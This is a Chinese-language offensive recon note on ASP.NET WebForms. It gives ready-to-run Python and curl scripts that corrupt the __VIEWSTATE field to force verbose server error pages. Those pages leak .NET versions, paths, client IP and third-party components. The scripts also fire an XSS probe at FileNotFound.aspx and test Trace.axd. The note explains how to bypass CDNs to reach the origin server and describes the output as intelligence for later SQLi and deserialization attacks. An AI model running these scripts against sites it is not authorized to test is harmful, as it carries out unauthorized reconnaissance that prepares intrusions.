# ASP.NET WebForms 篡改 ViewState → 未授权 YSOD 信息泄露（可复现笔记）

> 定位：这是「取证/指纹」原语，不是 getshell。升级边界（Trace.axd localOnly、YSOD 回显 HTML 编码、无源码/物理路径）见负向条目 `neg-aspnet-customerrors-traceaxd-upgrade-boundary`。

## 一、前置条件

- 目标是 ASP.NET WebForms：页面存在 `<input type="hidden" name="__VIEWSTATE" ...>`。
- 站点 `<customErrors mode="Off"/>`（生产误配）。RemoteOnly/On 时拿不到栈。
- 公网可直连源站（有 WAF/CDN 时需 `--noproxy '*'` 或 `--resolve host:443:源IP`）。
- 页面慢：实测正常 GET ~2s、触发 500 ~33s，超时必须 ≥120–180s。

## 二、可运行脚本（Python 3，requests）

```python
#!/usr/bin/env python3
# 用途：ASP.NET WebForms 未授权 YSOD 泄露取证
# 只读探测，不改数据；无凭据
import re, sys, requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://<HOST>/<path>/SignIn.aspx"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

s = requests.Session()
s.trust_env = False          # 绕过本机系统代理，避免代理 5xx 污染判据
H = {"User-Agent": UA}

# 1) 基线：取 __VIEWSTATE / __VIEWSTATEGENERATOR / 全部表单隐藏域
r = s.get(TARGET, headers=H, timeout=180)
print("[baseline]", r.status_code, len(r.text), "cookie:", s.cookies.get_dict())
vs = re.search(r'name="__VIEWSTATE"[^>]*value="([^"]*)"', r.text)
gen = re.search(r'name="__VIEWSTATEGENERATOR"[^>]*value="([^"]*)"', r.text)
if not vs:
    print("[-] 无 __VIEWSTATE，目标可能不是 WebForms；改打其它异常面")
    raise SystemExit(1)
viewstate = vs.group(1)
print("[viewstate] len=", len(viewstate), " generator=", gen.group(1) if gen else None)

# 2) 篡改 1 个 base64 字符（换字符，不截断）
i = len(viewstate) // 2
bad = viewstate[:i] + ("A" if viewstate[i] != "A" else "B") + viewstate[i+1:]

# 3) 原样回填其余隐藏域（这里以常见登录页为例，字段名按实际 HTML 调整）
data = {
    "__EVENTTARGET": "", "__EVENTARGUMENT": "", "__LASTFOCUS": "",
    "__VIEWSTATE": bad,
    "__VIEWSTATEGENERATOR": gen.group(1) if gen else "",
    "__VIEWSTATEENCRYPTED": "",
    "ctl00$cphHeader$MainMenu1$ddlLanguage": "en-US",
    "ctl00$cphTitle$txtUserName": "x",
    "ctl00$cphTitle$txtPassword": "x",
    "ctl00$cphTitle$btnSubmit": "Sign In",
}
r2 = s.post(TARGET, data=data, headers={**H, "Content-Type": "application/x-www-form-urlencoded"},
            timeout=240, allow_redirects=False)
print("[tamper]", r2.status_code, len(r2.text))
open("tamper_500.html", "w").write(r2.text)

# 4) 判据
body = r2.text
hit = ("Validation of viewstate MAC failed" in body) or ("ObjectStateFormatter.Deserialize" in body)
print("[verdict]", "VULNERABLE(YSOD)" if hit else "no detailed error")
for pat in (r"Client IP: ([^\s<]+)", r"Port: (\d+)", r"Path: ([^\s<]+)",
            r"Microsoft \.NET Framework Version:([\d.]+)", r"ASP\.NET Version:([\d.]+)"):
    m = re.search(pat, body)
    if m: print("   ", pat.split(":")[0], "=", m.group(1))
if 'customErrors mode="Off"' in body:
    print("    customErrors=Off (自证)")

# 5) 旁证：DevExpress 等模块指纹（请求校验异常栈）
fnf = TARGET.rsplit("/", 1)[0] + "/FileNotFound.aspx?aspxerrorpath=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
r3 = s.get(fnf, headers=H, timeout=240)
print("[fnf]", r3.status_code, len(r3.text))
print("    encoded:", "&lt;script&gt;" in r3.text, " raw XSS:", "<script>alert(1)</script>" in r3.text)
for m in set(re.findall(r"(?:DevExpress\.Web|System\.Web)[.\w]+\.\w+\(", r3.text)):
    print("    frame:", m.rstrip("("))

# 6) 旁证：ASP.NET tracing 是否启用
trace = TARGET.split("/app/")[0] + "/app/Trace.axd" if "/app/" in TARGET else TARGET.rsplit("/", 1)[0] + "/Trace.axd"
r4 = s.get(trace, headers=H, timeout=120)
print("[Trace.axd]", r4.status_code, "TraceHandler:", "TraceHandler" in r4.text)
```

## 三、手工 curl 版（最简）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASE='http://<HOST>/app/PublicPages/SignIn.aspx'

# 1) 取 viewstate
curl -s -m 180 -A "$UA" -c jar.txt -o signin.html "$BASE"
VS=$(grep -oE 'name="__VIEWSTATE"[^>]*value="[^"]*"' signin.html | sed -E 's/.*value="([^"]*)"/\1/')
GEN=$(grep -oE 'name="__VIEWSTATEGENERATOR"[^>]*value="[^"]*"' signin.html | sed -E 's/.*value="([^"]*)"/\1/')

# 2) 改中间 1 个字符
POS=$(( ${#VS} / 2 ))
BAD="${VS:0:$POS}A${VS:$((POS+1))}"

# 3) 回发
curl -s -m 240 -A "$UA" -b jar.txt -D hdr.txt -o ysod.html -w 'HTTP:%{http_code} size:%{size_download} t:%{time_total}\n' \
  -H 'Content-Type: application/x-www-form-urlencoded' "$BASE" \
  --data-urlencode "__EVENTTARGET=" --data-urlencode "__EVENTARGUMENT=" --data-urlencode "__LASTFOCUS=" \
  --data-urlencode "__VIEWSTATE=$BAD" --data-urlencode "__VIEWSTATEGENERATOR=$GEN" \
  --data-urlencode "__VIEWSTATEENCRYPTED=" \
  --data-urlencode 'ctl00$cphHeader$MainMenu1$ddlLanguage=en-US' \
  --data-urlencode 'ctl00$cphTitle$txtUserName=x' --data-urlencode 'ctl00$cphTitle$txtPassword=x' \
  --data-urlencode 'ctl00$cphTitle$btnSubmit=Sign In'

grep -aoE 'Validation of viewstate MAC failed|Client IP: [0-9.]+|Port: [0-9]+|ASP.NET Version:[0-9.]+' ysod.html
```

## 四、判据（三条同时看）

1. **主判据**：篡改 viewstate 的 POST 返回 `HTTP/1.1 500`，正文含
   `System.Web.HttpException: Validation of viewstate MAC failed`。
2. **栈**：出现 `ViewStateException.ThrowError → ObjectStateFormatter.Deserialize → HiddenFieldPageStatePersister.Load → Page.LoadAllState`，
   说明请求确实走到了页面状态加载阶段（不是 WAF/网关伪造的 500）。
3. **情报位**：`Version Information: Microsoft .NET Framework Version:x; ASP.NET Version:y`、
   `[ViewStateException: … Client IP / Port / Path / User-Agent / ViewState]`、
   末尾注释 `This error page might contain sensitive information because ASP.NET is configured to show verbose error messages using <customErrors mode="Off"/>`。

额外指纹：
- `FileNotFound.aspx?aspxerrorpath=<script>alert(1)</script>` → 500，栈中出现第三方控件模块（本例 `DevExpress.Web.ASPxHttpHandlerModule.BeginRequestHandler / ProcessRequestCore`、`DevExpress.Web.BinaryStorageSubscriber.RequestRecipient`），可判定站点用了 DevExpress WebForms 控件。输入以 `&quot;&lt;…` 实体编码回显 → **不构成 XSS**。
- `Trace.axd` → 403 + 正文 `Trace Error` + 栈 `System.Web.Handlers.TraceHandler.ProcessRequest` ⇒ tracing 已启用，仅被 `localOnly=true` 挡在远程；请求头伪造（XFF/X-Real-IP/Client-IP/Forwarded/Host:localhost）均无效，唯有从本机/SSRF 视角访问 `http://127.0.0.1/<app>/Trace.axd` 才能读到他人请求轨迹。

## 五、失败时的常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 500 但只有通用「Server Error」 | `customErrors=RemoteOnly/On` | 该目标无栈可读，换别的指纹面 |
| 回 200 正常页 | `__VIEWSTATE` 被清空而不是改坏 | 必须改字符，不要删字段 |
| 连接超时 | 页面渲染慢（实测异常路径约 33s） | `-m 180` 以上；先 GET 基线确认可达 |
| 500 是网关/代理页面 | 本机系统代理或 CDN 拦截 | `requests trust_env=False` / `curl --noproxy '*'`，必要时 `--resolve` 直连源 IP |
| 有 `__VIEWSTATE` 但改后仍 200 | 已启用 `ViewStateEncryptionMode=Always` 且页面无状态加载，或该页 ViewState 为服务端存储 | 换更有状态（表单/列表/分页）的 .aspx 页 |
| 非 WebForms | 无 `__VIEWSTATE` | 改打其它未捕获异常面：畸形 Cookie、超长请求头、类型错误参数、JSON body 等 |

## 六、情报价值与边界

可稳定获得：精确 .NET/ASP.NET 版本、虚拟路径、站点所用控件/模块、服务端视角的客户端 IP 与端口、UA、
以及 `customErrors` / `trace` 两个关键配置状态。

**不能**由此直接升级：无 machineKey 时 ViewState 反序列化不可行（MAC 校验失败正是证据）；
YSOD 的 Source Error 段在 `debug=false` 下不含源码行与物理路径；
`web.config` / `App_Data` / `bin` / `Global.asax` / `packages.config` 通常 404（IIS 已屏蔽）。
本条的正当用途是：为后续 SQLi / 文件读取 / 反序列化面提供版本-路径-组件级情报，并把 500 当作报错 oracle 使用。
